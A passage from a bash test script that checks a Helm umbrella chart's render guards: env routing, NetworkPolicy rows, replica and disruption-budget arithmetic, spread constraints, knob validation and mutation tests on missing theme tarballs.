expect_fail "a legacy-query component no graph node declares" \
  "names 'bogus' but dependencyGraph.opea has no 'bogus' node" \
  $(valid_flags) --set 'opea.legacyQuery.components={bogus}'
#     b) dataprep listed (it is the tier's own citizen):
expect_fail "dataprep listed in the legacy-query components" \
  "dataprep must not be listed in opea.legacyQuery.components" \
  $(valid_flags) --set 'opea.legacyQuery.components={dataprep}'
#     c) the gate on with nothing to own:
expect_fail "the legacy-query gate on with an empty components list" \
  "opea.legacyQuery.components is empty" \
  $(valid_flags) --set opea.legacyQuery.enabled=true --set opea.legacyQuery.components=null

# 37. The documented valid configuration must still render: a guard that
#     rejects a good deployment is a defect too.
expect_ok "the documented values render" $(valid_flags)

# expect_env_values <label> <deployment> <env> <expected>
#                    [<deployment> <env> <expected>...] -- [flags...]
#   The render must SUCCEED and every named workload must carry its env
#   row with the expected value. ONE render, every lane assertion — the
#   flags are shared, only the deployment/env/value triples differ (the
#   expect_render_contains_all precedent): a knob routed to the wrong
#   lane renders a correct-looking value in the WRONG document, which a
#   render-global needle cannot see, and re-rendering per assertion
#   spends a full chart render per lane. Workloads scanned: Deployments
#   and Jobs (the convergence job's rows live in a Job). The awk reads
#   the WHOLE render (each result prints at END) — an early exit under
#   pipefail SIGPIPEs the 700 KB render's writer, the same trap
#   expect_fail documents for grep -q. The row value reaches bash raw
#   and the compare happens there — no in-awk sentinel a value could
#   collide with.
expect_env_values() {
  local label="$1"; shift
  local triples=()
  while [ "${1:-}" != "--" ]; do
    triples+=("$1")
    shift
  done
  shift
  render_capture "$@"
  if [ "${GUARD_RC}" -ne 0 ]; then
    echo "FAIL: ${label} — the render FAILED:"
    printf '%s\n' "${GUARD_OUTPUT}" | head -6
    fails=$((fails + 1))
    return
  fi
  local i=0
  while [ "${i}" -lt "${#triples[@]}" ]; do
    local deploy="${triples[$i]}" env_name="${triples[$((i + 1))]}" expected="${triples[$((i + 2))]}"
    i=$((i + 3))
    local found
    found="$(printf '%s\n' "${GUARD_OUTPUT}" | awk -v want="${deploy}" -v env="${env_name}" '
      /^kind: /           { kind = $2; name = "" }
      (kind == "Deployment" || kind == "Job") && name == "" && /^  name: / { name = $2 }
      name == want && !done && (i = index($0, "- name: ")) > 0 {
        # Literal string compare on the remainder, not a regex built from
        # the env name: a name carrying a regex metachar would match the
        # wrong rows or none, silently.
        if (substr($0, i + 8) == env) {
          getline v
          sub(/^[[:space:]]*value: ?/, "", v)
          gsub(/"/, "", v)
          result = v
          done = 1
        }
      }
      END { print done ? result : "<absent>" }
    ')"
    if [ "${found}" != "${expected}" ]; then
      echo "FAIL: ${label} — ${deploy} carries ${env_name}=${found}, expected ${expected}"
      fails=$((fails + 1))
    else
      echo "PASS: ${label} — ${deploy} renders ${env_name}=${expected}"
    fi
  done
}

# 38. The knob-contract renders (#2427, #2433): ONE values key routes
#     RERANKING_STRATEGY to every lane that reads it, and the boolean
#     env knobs accept the spellings the compose lane accepts (a quoted
#     capitalized "true" is ON; "1" is OFF — every consumer parses
#     `.lower() == "true"`). The tier flags below are the smallest set
#     that renders all three lanes at once: chatqna AND the retriever
#     ride the legacy-query components list (the default membership is
#     [chatqna, embedding, retriever, reranker, translation], so their
#     gate answers to opea.legacyQuery.enabled — opea.enabled alone
#     leaves them unrendered), and the agent tier's budget rows come from
#     the chart's own values (the CI fixture that used to carry them is
#     gone — it had nothing left to override).
tier_flags() {
  valid_flags
  printf '%s\n' --set opea.enabled=true --set opea.legacyQuery.enabled=true \
    --set agent.enabled=true --set opea.gpu.nodeHost=https://gpu.ci-render.local:444
}
#     a) the retrieval tier's key is the single home: one override moves
#        chatqna, the retriever and the retrieval service that serves the
#        agent's corpus reads together (compose parity — one .env line
#        tunes those lanes; #2464 moved the family behind retrieval-service);
expect_env_values "the RERANKING_STRATEGY override reaches every lane that reads it" \
  test-genieai-umbrella-chatqna RERANKING_STRATEGY threshold \
  test-genieai-umbrella-retriever RERANKING_STRATEGY threshold \
  test-genieai-umbrella-retrievalservice RERANKING_STRATEGY threshold \
  -- $(tier_flags) --set opea.retriever.rerankingStrategy=threshold
#     a2) the embedding query instruction is one key for both consumers
#        (#2451): the retriever's query leg and the retrieval service the
#        agent reads through render opea.embedding.queryInstructions, the
#        same key the compose lane's EMBEDDING_QUERY_INSTRUCTIONS row tunes;
expect_env_values "the embedding query instruction reaches both consumers" \
  test-genieai-umbrella-retriever EMBEDDING_QUERY_INSTRUCTIONS "Search query" \
  test-genieai-umbrella-retrievalservice EMBEDDING_QUERY_INSTRUCTIONS "Search query" \
  -- $(tier_flags) --set 'opea.embedding.queryInstructions=Search query'
#     b) the legacy chatqna key stays effective for its deprecation
#        window: an existing overlay must keep tuning its lane;
expect_env_values "the deprecated chatqna key still routes chatqna" \
  test-genieai-umbrella-chatqna RERANKING_STRATEGY adaptive \
  -- $(tier_flags) --set opea.chatqna.rerankingStrategy=adaptive
#     c) the boolean spellings: quoted "True" is ON on both lanes that
#        render the knob;
expect_env_values "a quoted capitalized boolean renders ON" \
  test-genieai-umbrella-retriever RETRIEVER_HYBRID_RETRIEVAL_ENABLED "true" \
  test-genieai-umbrella-retrievalservice RETRIEVER_HYBRID_RETRIEVAL_ENABLED "true" \
  -- $(tier_flags) --set-string opea.retriever.retrieverHybridRetrievalEnabled=True
#     d) "1" is OFF — accepting it would CREATE a divergence: compose
#        reads `=1` as OFF (`.lower() == "true"` never matches), and the
#        schema must keep refusing numbers outright;
expect_env_values "the \"1\" spelling stays OFF" \
  test-genieai-umbrella-retriever RETRIEVER_HYBRID_RETRIEVAL_ENABLED "false" \
  -- $(tier_flags) --set-string opea.retriever.retrieverHybridRetrievalEnabled=1
expect_fail "a numeric boolean knob is still refused" \
  "want boolean" \
  $(tier_flags) --set opea.retriever.retrieverHybridRetrievalEnabled=1
#     e) the smtp boolean rows ride the same helper: a quoted
#        capitalized spelling renders ON — the realm's smtpServer
#        fields parse Boolean.parseBoolean (case-insensitive "true"
#        only), exactly the helper's predicate. The row lives in the
#        convergence JOB, which this helper scans beside the
#        Deployments. The base fixture already carries the smtp block
#        (from/host/port/starttls); the --set-string appends after it
#        and overrides the spelling.
expect_env_values "a quoted capitalized smtp flag renders ON" \
  test-genieai-umbrella-keycloak-convergence EMAIL_SMTP_STARTTLS "true" \
  -- $(valid_flags) --set-string data.keycloak.smtp.starttls=True

# 38b. The pii-service is DEPLOYED by the union of its two consumers
#      (#2772): with the OKF pillar alone the sidecar runs, so the agent
#      is handed its URL and BOTH NetworkPolicy halves admit the traffic
#      - an OKF-only deployment that names the service but drops its
#      packets is the half-wired declaration this guards. The web-search
#      sub-tier is OFF in these renders: the rows below must not depend on
#      it. The URL row is asserted on the agent's Deployment document
#      (`agentservice` - the values key `agentService`; `agent-service`
#      names only the NetworkPolicy and the PDB). Kept after the
#      expect_env_values definition: a call before it is a silent no-op
#      under `set -uo pipefail` (no -e).
okf_agent_flags() {
  valid_flags
  printf '%s\n' --set agent.enabled=true --set okf.enabled=true \
    --set opea.gpu.nodeHost=https://gpu.ci-render.local:444
}
expect_env_values "the OKF pillar alone wires the agent to the pii-service" \
  test-genieai-umbrella-agentservice PII_SERVICE_URL http://pii-service:8000 \
  -- $(okf_agent_flags)

# The two policy halves, per DOCUMENT (a render-global needle cannot tell
# which policy carries the row): the agent-service policy's egress row to
# the pii-service, and the pii-service policy's ingress row from the agent.
# The needle is the row HEADER plus its first field line (grep -F has no
# multi-line match): the peer podSelector's component label sits two lines
# under the `- to:` that only an egress/ingress row carries.
expect_doc_contains_all "the OKF pillar alone admits the agent-to-pii traffic (agent egress)" \
  "NetworkPolicy:agent-service" \
  "genieai.io/component: pii-service" \
  -- $(okf_agent_flags)
expect_doc_contains_all "the OKF pillar alone admits the agent-to-pii traffic (pii ingress)" \
  "NetworkPolicy:pii-service" \
  "genieai.io/component: agent-service" \
  -- $(okf_agent_flags)
# The peer row follows the agent's DEPLOYMENT too: with the agent tier off
# (the OKF pillar alone still runs the sidecar) no agent-service pod exists,
# so the policy must not admit one. `0:` is the count form's absence.
expect_doc_contains_all "the OKF pillar without the agent admits no agent-to-pii traffic" \
  "NetworkPolicy:pii-service" \
  "0:genieai.io/component: agent-service" \
  -- \
  $(valid_flags) --set okf.enabled=true $(tier_off_switches)

# 38c. The ragas sidecar's credential-scoping anchor (#2771): VLLM_ENDPOINT
#      is what the #1209 rule compares the judge base against. A deleted row
#      passes every other gate while the rule goes inert again - the
#      injected GPU bearer then travels to whatever RAGAS_JUDGE_BASE_URL
#      names. The value is the OPEA tier's LLM endpoint (external nodeHost
#      here), the same base the judge URL is derived from.
expect_env_values "the ragas sidecar carries its credential-scoping anchor" \
  test-genieai-umbrella-ragas-service VLLM_ENDPOINT https://gpu.ci-render.local:444/llm \
  -- $(valid_flags) --set okf.enabled=true --set opea.gpu.nodeHost=https://gpu.ci-render.local:444

# 38. The OKF tier's HIGH-AVAILABILITY posture (ADR agentic-018 T13, ruling
#     R1): okf-server is the single authorization authority and must answer
#     while a pod is lost, so it runs TWO replicas behind a
#     PodDisruptionBudget. The budget is not "present" — its minAvailable
#     is the ARITHMETIC replicas - 1, so a voluntary disruption (a node
#     drain) can never take the resolver down. The gate reads the
#     arithmetic and refuses anything else BY NAME.
#
#     The tier is dark by default (okf.enabled), so these cases switch it
#     on; the GPU endpoint is what the tier's sibling templates require.
okf_flags() {
  echo "--set okf.enabled=true --set opea.gpu.nodeHost=https://gpu.ci-render.local:444"
}

expect_fail "the OKF tier with a budget that is not replicas - 1" \
  "podDisruptionBudget.minAvailable must be replicas - 1 (1), got 2" \
  $(valid_flags) $(okf_flags) --set okf.server.podDisruptionBudget.minAvailable=2

# The schema types the replica count (integer|null, minimum 1), so a value
# it cannot interpret is refused BEFORE the template reads it - with the
# path that names it. The template's own check stays as the second line of
# defence (the chart's other count guards work the same way: the schema
# refuses the nonsense, the template refuses the wrong arithmetic).
expect_fail "the OKF tier with a replica count the schema cannot interpret" \
  "at '/okf/server/replicas': got string, want null or integer" \
  $(valid_flags) $(okf_flags) --set okf.server.replicas=abc

expect_fail "the OKF tier with a replica count below the HA floor" \
  "at '/okf/server/replicas': minimum: got 0, want 2" \
  $(valid_flags) $(okf_flags) --set okf.server.replicas=0

# The FLOOR is judged on the RESOLVED count (ADR agentic-018 T13: replicas
# >= 2): an unset count resolves through the cluster profile, and the tier
# renders nothing less than two - the single authorization authority must
# answer while a pod is lost. Both spellings of "unset" are refused here.
expect_fail "the OKF tier with an unset per-service replica count" \
  "the HA posture needs at least 2 replicas" \
  $(valid_flags) $(okf_flags) --set services.okf-server.replicas=null

#     An explicit 1 is refused by the SCHEMA (the floor is typed too); the
#     case above proves the render-time floor on the RESOLVED count.
expect_fail "the OKF tier with an explicit single replica" \
  "at '/services/okf-server/replicas': minimum: got 1, want 2" \
  $(valid_flags) $(okf_flags) --set services.okf-server.replicas=1

#     The shipped posture renders: two replicas, and the budget beside
#     them. The values are asserted per DOCUMENT (the render carries
#     several replicas: lines and several budgets), so each needle
#     discriminates on its own.
expect_doc_contains_all "the OKF tier's budget keeps one pod standing" \
  "PodDisruptionBudget:test-genieai-umbrella-okf-server" \
  "minAvailable: 1" \
  -- $(valid_flags) $(okf_flags)

#     The replicas are APART: without a spread constraint both pods can
#     land on one node, and the second replica then buys nothing against a
#     node loss - the whole point of the HA posture. The two-replicas
#     needle rides this same document/render (one render serves all three
#     Deployment assertions).
#     The constraint must be a LIVE one: a spread constraint without a
#     label selector matches NO pods upstream (LabelSelectorAsSelector(nil)
#     is labels.Nothing()), counts nothing and never binds - so the guard
#     asserts the selector the factory fills in, beside the constraint's
#     own fields. The component needle is the UNQUOTED spelling on purpose:
#     the pod template's label block quotes that value, so only the
#     constraint's selector can satisfy this needle - a guard satisfied by
#     the pod labels would pass an inert or partial selector.
expect_doc_contains_all "the OKF tier's replicas are spread apart" \
  "Deployment:test-genieai-umbrella-okf-server" \
  "replicas: 2" \
  "topologySpreadConstraints:" \
  "maxSkew: 1" \
  "topologyKey: kubernetes.io/hostname" \
  "whenUnsatisfiable: ScheduleAnyway" \
  "labelSelector:" \
  "matchLabels:" \
  "app.kubernetes.io/component: okf-server" \
  -- $(valid_flags) $(okf_flags)

#     Two constraints at once — the multi-constraint render no other gate
#     sees. Two properties, both about the factory's fill-in:
#     1. The RELEASE labels are authoritative: constraint 0 tries to
#        override `component` with `other` — if the operator's value won,
#        the constraint would select pods that do not exist and bind
#        nothing (and the unquoted selector needle would go missing too).
#     2. No leak BETWEEN constraints: constraint 1 carries no selector of
#        its own and must NOT inherit constraint 0's operator extras
#        (`pool: blue`). Sprig's merge functions mutate their destination
#        in place — a shared dict passed as destination leaks the first
#        constraint's labels into every later one.
#     The counts are a different API from expect_doc_contains_all's
#     presence-only needles (>=2 present, ==0 override, ==1 extra), so the
#     case keeps its own arithmetic — but the render goes through
#     render_capture and the document through the SHARED doc_for slicer,
#     so the mechanics stay in one copy.
render_capture $(valid_flags) $(okf_flags) \
  --set 'okf.server.topologySpreadConstraints[0].maxSkew=1' \
  --set 'okf.server.topologySpreadConstraints[0].topologyKey=kubernetes.io/hostname' \
  --set 'okf.server.topologySpreadConstraints[0].whenUnsatisfiable=ScheduleAnyway' \
  --set 'okf.server.topologySpreadConstraints[0].labelSelector.matchLabels.pool=blue' \
  --set 'okf.server.topologySpreadConstraints[0].labelSelector.matchLabels.app\.kubernetes\.io/component=other' \
  --set 'okf.server.topologySpreadConstraints[1].maxSkew=1' \
  --set 'okf.server.topologySpreadConstraints[1].topologyKey=kubernetes.io/namespaces' \
  --set 'okf.server.topologySpreadConstraints[1].whenUnsatisfiable=DoNotSchedule'
okf_spread_doc=""
if [ "${GUARD_RC}" -eq 0 ]; then okf_spread_doc="$(doc_for "Deployment:test-genieai-umbrella-okf-server")"; fi
okf_component="$(printf '%s\n' "${okf_spread_doc}" | grep -cF 'app.kubernetes.io/component: okf-server')"
okf_override="$(printf '%s\n' "${okf_spread_doc}" | grep -cF 'app.kubernetes.io/component: other')"
okf_pool="$(printf '%s\n' "${okf_spread_doc}" | grep -cF 'pool: blue')"
if [ "${GUARD_RC}" -ne 0 ]; then
  echo "FAIL: the OKF tier's spread fill-in — the two-constraint render FAILED:"
  printf '%s\n' "${GUARD_OUTPUT}" | head -6
  fails=$((fails + 1))
elif [ "${okf_component:-0}" -lt 2 ] || [ "${okf_override:-0}" -ne 0 ] || [ "${okf_pool:-0}" -ne 1 ]; then
  echo "FAIL: the OKF tier's spread fill-in — release labels must win the conflict (component: okf-server in BOTH selectors, got ${okf_component}), the operator override must lose (component: other x${okf_override}), and constraint 0's extras must NOT leak into constraint 1 (pool: blue x${okf_pool}):"
  printf '%s\n' "${okf_spread_doc}" | grep -A12 "topologySpreadConstraints:" | head -30
  fails=$((fails + 1))
else
  echo "PASS: the OKF tier's spread fill-in — release labels win the conflict, the operator override loses, and nothing leaks between constraints"
fi

#     The derivation budget (#2726): OKF_AUTHZ_RATE_LIMIT_MAX reaches the
#     workload with the shipped default, and an explicit 0 renders
#     VERBATIM - it is the documented "disabled" spelling the raw-capacity
#     probe run requires, and Sprig's `default` treats 0 as empty, so a
#     `| default` regression would silently ship 20000 instead.
#     ONE render, both assertions: the 0 override also carries the row,
#     and the default case is the same render without the override.
expect_env_values "the OKF derivation budget" \
  test-genieai-umbrella-okf-server OKF_AUTHZ_RATE_LIMIT_MAX 0 \
  -- $(valid_flags) $(okf_flags) --set okf.server.authzRateLimitMax=0

expect_env_values "the OKF derivation budget carries its default" \
  test-genieai-umbrella-okf-server OKF_AUTHZ_RATE_LIMIT_MAX 20000 \
  -- $(valid_flags) $(okf_flags)

# 40. The run-event trace's sink guard (ADR-018 R2, #2409): the trace
#     is a diagnostic whose retention is the LOG sink's figure — a
#     deployment that serves agent runs with the logs tier OFF would
#     emit the trace nowhere (best-effort delivery to no sink at all).
#     The render refuses by name: agent.enabled with
#     observability.logs.enabled=false fails, the logs tier on renders.
expect_fail "the agent tier without the log sink its trace needs" \
  "the agent serves runs whose run-event trace needs the log sink" \
  $(valid_flags) --set agent.enabled=true --set observability.logs.enabled=false
expect_ok "the agent tier with the log sink its trace needs" \
  $(valid_flags) --set agent.enabled=true --set observability.logs.enabled=true --set opea.gpu.nodeHost=https://gpu.ci-render.local:444

# 41. The HALF-ACTIVATION posture (the rollback path): the agent tier off
#     with the legacy family on is a legitimate deployment — the backend
#     answers with the LEGACY leg. The refusals in 11b/11c cover the OTHER
#     posture (tier off, legacy retired), so nothing pinned this one: a
#     backend whose AGENT_ENABLED row always read "1" rendered green here
#     while the agent workload it pointed at was never deployed — a
#     deployment with the agent switched off answering through the agent.
#     Two assertions: the row reads "0", and none of the tier's five
#     objects renders beside it.
expect_env_values "the tier-off backend answers with the legacy leg" \
  test-genieai-umbrella-backend AGENT_ENABLED 0 \
  -- $(valid_flags) $(tier_off_switches)

# The five objects of the tier, by the names they render under: the
# Deployment the tier runs, the Service the backend would dial, the tool
# catalog the agent mounts, the store-migration one-shot, and the
# disruption budget. The tier-off posture renders NONE of them — an orphan
# Service or a stranded Job is a workload a deployment pays for and nothing
# serves. ONE render for the five needles (the plural sibling of
# expect_render_lacks): the flags are shared, only the assertions differ.
expect_render_lacks_all "the tier-off posture renders no agent workload" \
  "name: test-genieai-umbrella-agentservice" \
  "name: agent-service" \
  "name: agent-tool-catalog" \
  "name: test-genieai-umbrella-agent-run-store-migrations" \
  "name: test-genieai-umbrella-agent-service-pdb" \
  -- $(valid_flags) $(tier_off_switches)

# 42. The tier's budget knobs are read fail-closed at RUN time, so a knob
#     that is not a positive number is discovered on a pod that is already
#     rolled out (a 503, on an installed deployment). The render refuses it
#     by name instead. Two spellings: garbage text, and a zero (the runtime
#     refuses both).
expect_fail "the agent tier with a non-numeric budget knob" \
  "the mandatory agent knobs are not whole numbers of at least 1" \
  $(valid_flags) --set agent.enabled=true --set 'agent.server.env.AGENT_RUN_MAX_STEPS=abc'

expect_fail "the agent tier with a zero budget knob" \
  "the mandatory agent knobs are not whole numbers of at least 1" \
  $(valid_flags) --set agent.enabled=true --set 'agent.server.env.AGENT_RUN_MAX_STEPS=0'

# 42b. The backend's translation allowances get the same shape check (one
#      home): a value that is not a number of at least 1 is refused at
#      render, not on a pod that is already rolled out. The zero case is
#      also the map-shape case: the operator set a number, so the
#      refusal must say "not a number", not "not set" (an integer 0
#      collapses to empty under sprig's default).
expect_fail "the agent tier with a non-numeric translation allowance" \
  "agentic translation knobs are not whole numbers of at least 1" \
  $(valid_flags) --set 'services.backend.env.AGENT_TRANSLATION_MAX_TOKENS=abc'

expect_fail "the agent tier with a zero translation allowance" \
  "agentic translation knobs are not whole numbers of at least 1" \
  $(valid_flags) --set 'services.backend.env.AGENT_TRANSLATION_MAX_TOKENS=0'

expect_fail "the agent tier with a fractional budget knob" \
  "the mandatory agent knobs are not whole numbers of at least 1" \
  $(valid_flags) --set agent.enabled=true --set 'agent.server.env.AGENT_RUN_MAX_STEPS=0.5'

# A DECIMAL spelling of a whole-number knob: the run surface's integer
# readers reject it outright (int("8.0") raises), so the render must
# refuse it too - a value the chart admits is a value no pod refuses.
expect_fail "the agent tier with a decimal budget knob" \
  "the mandatory agent knobs are not whole numbers of at least 1" \
  $(valid_flags) --set agent.enabled=true --set 'agent.server.env.AGENT_RUN_MAX_STEPS=8.0'

# The same rule for a genuine FRACTION, above the floor: the shape branch
# refuses it, not the floor (which only "0" reaches), so the pair of cases
# says a fraction is refused whatever its magnitude.
expect_fail "the agent tier with a fractional budget knob above the floor" \
  "the mandatory agent knobs are not whole numbers of at least 1" \
  $(valid_flags) --set agent.enabled=true --set 'agent.server.env.AGENT_RUN_MAX_STEPS=8.5'

# The backend's allowances: its reader TRUNCATES a decimal, so the render
# refuses it and NAMES it rather than letting a budget change silently.
expect_fail "the agent tier with a decimal translation allowance" \
  "agentic translation knobs are not whole numbers of at least 1" \
  $(valid_flags) --set 'services.backend.env.AGENT_TRANSLATION_MAX_TOKENS=40000.0'

# 43. The corpus graph has ONE home: the retriever's corpus graph, else the
#     dataprep's, else "GRAPH" (genieai-umbrella.corpusGraphName). Every
#     consumer reads it - the retriever, the dataprep, the backend and the
#     agent's declared corpus. A consumer with its own precedence names a
#     graph the others do not serve: the dataprep wrote to MYGRAPH while
#     the retriever, the backend and the agent's declared corpus read
#     GRAPH, so the corpus the deployment WRITES is not the corpus it
#     READS. The case renders the divergence (the retriever's graph
#     cleared, the dataprep's named) and asserts every consumer agrees.
expect_env_values "the corpus graph has one home across the consumers" \
  test-genieai-umbrella-dataprep ARANGO_GRAPH_NAME MYGRAPH \
  test-genieai-umbrella-retriever ARANGO_GRAPH_NAME MYGRAPH \
  test-genieai-umbrella-agentservice ARANGO_GRAPH_NAME MYGRAPH \
  test-genieai-umbrella-agentservice AGENT_AUTHORIZED_GRAPHS MYGRAPH \
  test-genieai-umbrella-backend ARANGO_GRAPH_NAME MYGRAPH \
  -- $(tier_flags) --set 'opea.retriever.arangoGraphName=' \
  --set 'opea.dataprep.arangoGraphName=MYGRAPH'

# ------------------------------------------------------------------------
# The identity-assets chart's guards (#3061) + the frontend branding
# surface (#3102). The theme tarball's `required` guard moved OUT of the
# umbrella with the ConfigMap (#3061) — it now lives in
# charts/genieai-identity-assets/templates/keycloak-theme-configmap.yaml,
# a separate HelmRelease. These cases render THAT chart through the SAME
# helpers as every guard above (GUARD_CHART/GUARD_KUBE_VERSION override
# render_capture's target — the matcher discipline lives in one copy),
# with the same kube-version fixture. The mutation gate (tarball deleted
# from a throwaway tree copy) keeps its own plumbing because it judges a
# PRE-CAPTURED render — the copy's dependency rebuild cannot ride the
# helpers' single render call.
identity_chart="$(dirname "${CHART}")/genieai-identity-assets"
identity_kube="$(cat "$(dirname "${CHART}")/ci/kube-version")"
# The valid configuration renders the ConfigMap the Keycloak CR mounts.
GUARD_CHART="${identity_chart}" GUARD_KUBE_VERSION="${identity_kube}" \
  expect_render_contains_all "the identity-assets chart's valid configuration" \
  "name: keycloak-theme" "keycloak-themes.tgz:" --
# The mutation gate: the same chart tree with the genieai-assets tarball
# DELETED must fail the render with the guard's message. The copy is
# throwaway; the vendored dependency tarballs are rebuilt inside it by
# helm dependency update (file:// deps resolve from the copied tree) —
# copying pre-built tarballs here would defang the mutation (the copied
# assets subchart would still carry the tarball).
identity_guard_dir="$(mktemp -d)"
cp -R "$(dirname "${CHART}")/genieai-common" "$(dirname "${CHART}")/genieai-assets" "$(dirname "${CHART}")/genieai-identity-assets" "${identity_guard_dir}/"
rm "${identity_guard_dir}/genieai-assets/files/keycloak-themes.tgz"
identity_guard_out="$(helm dependency update "${identity_guard_dir}/genieai-identity-assets" >/dev/null 2>&1; helm template test "${identity_guard_dir}/genieai-identity-assets" -n "${NS}" --kube-version "${identity_kube}" 2>&1)"
identity_guard_rc=$?
rm -rf "${identity_guard_dir}"
if [ "${identity_guard_rc}" -eq 0 ]; then
  echo "FAIL: the identity-assets chart without the genieai-assets tarball — the render SUCCEEDED; the guard did not fire"
  fails=$((fails + 1))
elif [[ "${identity_guard_out}" != *"missing files/keycloak-themes.tgz in the chart — run \`make keycloak-theme\` and commit the tarball"* ]]; then
  echo "FAIL: the identity-assets chart without the genieai-assets tarball — the render failed, but not with the expected message:"
  printf '%s\n' "${identity_guard_out}" | head -6
  fails=$((fails + 1))
else
  echo "PASS: the identity-assets chart without the genieai-assets tarball — guard fired"
fi
# The release-namespace guard, mutation-gated like every other one: an
# install whose release namespace differs from the values namespace (a
# missing targetNamespace on the HelmRelease, a bare `helm install -n
# other`) must FAIL the render, not write the ConfigMap where nothing
# mounts it.
GUARD_CHART="${identity_chart}" GUARD_KUBE_VERSION="${identity_kube}" \
  expect_fail "the identity-assets chart with a mismatched release namespace" \
  "must equal the release namespace" -n otherns

# The frontend branding surface (#3102). services.frontend.branding.image
# EMPTY (the default) must render NO branding plumbing — the deployment
# stays byte-identical to the pre-#3102 one and the image's baked
# /app/dist/config serves; SET, it must render the initContainer, the
# emptyDir and the /app/dist/config mount (the compose bind mount's
# analog). Presence rides the shared helper; absence has no helper (the
# one negative case), so it keeps an inline substring test.
expect_render_contains_all "frontend branding with an explicit image" \
  "apply-frontend-branding" "registry.example/genie-branding:v1" "mountPath: /app/dist/config" \
  -- $(valid_flags) --set services.frontend.branding.image=registry.example/genie-branding:v1
# EXECUTE-class check on the rendered copier, not just a string match: the
# syntax class (a shell compound group followed by cp) is exactly what a
# substring check waved through while every branded pod failed at init
# (the global-3 find on #3102). sh -n parses without running.
branding_render="$(mktemp)"
if ! helm template "${RELEASE}" "${CHART}" -n "${NS}" --kube-version "$(cat "$(dirname "${CHART}")/ci/kube-version")" $(valid_flags) --set services.frontend.branding.image=registry.example/genie-branding:v1 > "${branding_render}" 2> "${branding_render}.err"; then
  echo "FAIL: the branding copier parse check — the branded RENDER itself failed:"
  tail -3 "${branding_render}.err"
  rm -f "${branding_render}" "${branding_render}.err" "${branding_render}.cmd"
  fails=$((fails + 1))
fi
python3 - "${branding_render}" <<'PYX' > "${branding_render}.cmd" 2>/dev/null || true
import sys, yaml
docs = [d for d in yaml.safe_load_all(open(sys.argv[1])) if d]
dep = next(d for d in docs if d.get('kind') == 'Deployment' and d['metadata']['name'].endswith('-frontend'))
init = next(c for c in dep['spec']['template']['spec']['initContainers'] if c['name'] == 'apply-frontend-branding')
print(init['command'][2])
PYX
if [ -f "${branding_render}" ]; then
  if [ -s "${branding_render}.cmd" ] && sh -n "${branding_render}.cmd" 2>/dev/null; then
    echo "PASS: the branding copier's rendered command parses under sh"
  else
    echo "FAIL: the branding copier's rendered command does not parse under sh (a branded pod would die at init):"
    if [ -s "${branding_render}.cmd" ]; then head -c 200 "${branding_render}.cmd"; else echo "(command not extractable from the render)"; fi
    echo
    fails=$((fails + 1))
  fi
  rm -f "${branding_render}" "${branding_render}.cmd" "${branding_render}.err" 2>/dev/null || true
fi
render_capture $(valid_flags)
branding_unset="${GUARD_OUTPUT}"
if [[ "${branding_unset}" == *"apply-frontend-branding"* || "${branding_unset}" == *"frontend-branding"* || "${branding_unset}" == *"/app/dist/config"* ]]; then
  echo "FAIL: frontend branding with the default (empty) image — branding plumbing (initContainer, volume/mount or a /app/dist/config mount) rendered UNBIDDEN; the default deployment is no longer byte-identical to the pre-#3102 one"
  fails=$((fails + 1))
else
  echo "PASS: frontend branding with the default (empty) image — no branding plumbing renders"
fi

# The umbrella-side checksum guard (#3061 follow): the deleted theme
# ConfigMap took its `required` off this chart, and the checksum
# annotation now carries its own — an umbrella render whose genieai-assets
# tree lacks the tarball must FAIL (the old failure mode was
# sha256-of-empty rolling pods on a bogus annotation). Same mutation
# pattern as the identity chart's: a throwaway tree copy without the
# tarball, pre-captured verdict.
checksum_dir="$(mktemp -d)"
cp -R "$(dirname "${CHART}")/genieai-common" "$(dirname "${CHART}")/genieai-assets" "$(dirname "${CHART}")/genieai-umbrella" "${checksum_dir}/"
rm "${checksum_dir}/genieai-assets/files/keycloak-themes.tgz"
# Seed the copy's vendored tarballs from the checkout's own for the
# gateway dep (helm dependency update here would fetch the OCI gateway
# chart — network-dependent on an offline runner for a local gate) — and
# RE-PACKAGE the mutated genieai-assets from its copied SOURCE: seeding
# the checkout's assets tarball would smuggle the deleted theme back in
# (the vendored tgz carries the files the template reads) and the guard
# would not fire. helm package is local-only.
mkdir -p "${checksum_dir}/genieai-umbrella/charts"
cp "${CHART}"/charts/genieai-common-*.tgz "${CHART}"/charts/gateway-helm-*.tgz "${checksum_dir}/genieai-umbrella/charts/" || { echo "FAIL: the checksum mutation could not seed its vendored tarballs (a fresh clone has none - run helm dependency update first)"; fails=$((fails + 1)); }
helm package "${checksum_dir}/genieai-assets" -d "${checksum_dir}/genieai-umbrella/charts/" >/dev/null 2>&1
checksum_out="$(helm template test "${checksum_dir}/genieai-umbrella" -n "${NS}" --kube-version "$(cat "$(dirname "${CHART}")/ci/kube-version")" $(valid_flags) 2>&1)"
checksum_rc=$?
rm -rf "${checksum_dir}"
if [ "${checksum_rc}" -eq 0 ]; then
  echo "FAIL: the umbrella without the genieai-assets tarball — the render SUCCEEDED; the checksum guard did not fire"
  fails=$((fails + 1))
elif [[ "${checksum_out}" != *"missing files/keycloak-themes.tgz in the genieai-assets chart"* ]]; then
  echo "FAIL: the umbrella without the genieai-assets tarball — the render failed, but not with the expected message:"
  printf '%s\n' "${checksum_out}" | head -6
  fails=$((fails + 1))
else
  echo "PASS: the umbrella without the genieai-assets tarball — checksum guard fired"
fi

if [ "${fails}" -ne 0 ]; then
  echo
  echo "${fails} render guard(s) did not behave as documented."
  exit 1
fi
echo
echo "every render guard fired as documented, and the valid configuration rendered"
